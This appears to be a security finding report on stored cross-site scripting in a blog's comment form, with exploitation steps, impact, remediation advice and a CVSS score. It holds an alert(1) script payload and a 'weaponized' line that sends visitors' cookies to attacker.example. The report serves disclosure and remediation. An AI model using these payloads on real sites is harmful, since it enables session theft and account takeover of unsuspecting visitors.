# Title: Stored Cross-Site Scripting (XSS) in Blog Comments (HTML Context, Nothing Encoded)

## Description
The application is vulnerable to Stored (persistent) Cross-Site Scripting in the blog comment functionality. User-supplied comment content is saved to the database and later rendered into the HTML of the blog post page without any output encoding or sanitization. Every visitor who views the post executes the attacker's injected JavaScript — no per-victim interaction with a crafted link is required.

## Steps to Exploit
1. Navigate to a blog post and locate the comment submission form.
2. In the comment field, enter a JavaScript payload.
3. Provide valid values for the other required fields (name, email, website).
4. Submit the comment.
5. Reload the blog post (or have any user view it) and observe the script executing.

## Proof of Concept

**Payload (comment field):**
```html
<script>alert(1)</script>
```

**Stored (vulnerable) rendering on the post page:**
```html
<section class="comment"> 
  <p><script>alert(1)</script></p>
</section>
```

When any user loads the blog post, the stored `<script>` executes (`alert(1)`), confirming persistent XSS.

**Weaponized example (session hijacking):**
```html
<script>new Image().src='https://attacker.example/c='+document.cookie;</script>
```

![5201](images/5201.png)
![5202](images/5202.png)
![5203](images/5203.png)

## Impact
- Persistent execution of attacker JavaScript against *every* visitor of the affected page.
- Mass session/cookie theft and account takeover, including administrators.
- Worming, defacement, phishing, and arbitrary actions on behalf of victims.
- High blast radius because no victim-specific link is needed.
- Significant loss of confidentiality and integrity.

## Mitigation / Remediation
1. Apply context-aware output encoding when rendering stored user content into HTML.
2. Sanitize rich input server-side with a vetted allow-list library (e.g., DOMPurify on output / a server-side sanitizer).
3. Implement a strong Content Security Policy (CSP).
4. Use framework auto-escaping and avoid raw HTML insertion.

## CVSS Score
**CVSS v3.1 Score: 6.1 (Medium)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`

### CVSS Justification
- **Attack Vector: Network** — Delivered via a stored web resource.
- **Attack Complexity: Low** — A simple payload triggers execution.
- **Privileges Required: None** — Any user can post a comment.
- **User Interaction: Required** — A victim must view the affected page (though this happens organically for stored XSS).
- **Scope: Changed** — Code executes in victims' browser contexts, separate from the server.
- **Confidentiality Impact: Low** — Access to victim session data/cookies.
- **Integrity Impact: Low** — Limited modification of content/actions in victim sessions.
- **Availability Impact: None** — No service disruption.
